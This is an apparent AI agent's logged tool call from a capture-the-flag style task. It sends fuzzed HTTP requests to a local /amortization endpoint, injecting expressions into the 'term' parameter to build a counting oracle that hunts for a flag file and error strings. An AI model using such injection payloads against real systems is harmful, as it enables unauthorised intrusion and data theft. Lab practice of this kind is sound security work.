# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":60,"max-requests":12,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["B().count(%27flag%27)*1","B().count(%27FLAG%27)*1","B().count(%27CTF%27)*1","B().count(%27ctf%27)*1","B().count(%27cat%27)*1","B().count(%27denied%27)*1","B().count(%27Permission%27)*1","B().count(%27f%27)*1","B().count(%27lag%27)*1","B().count(%27 No%27)*1","B().count(%27file%27)*1","B().count(%27such%27)*1"]}},"identifier":"fullchain_count_oracle"}
```

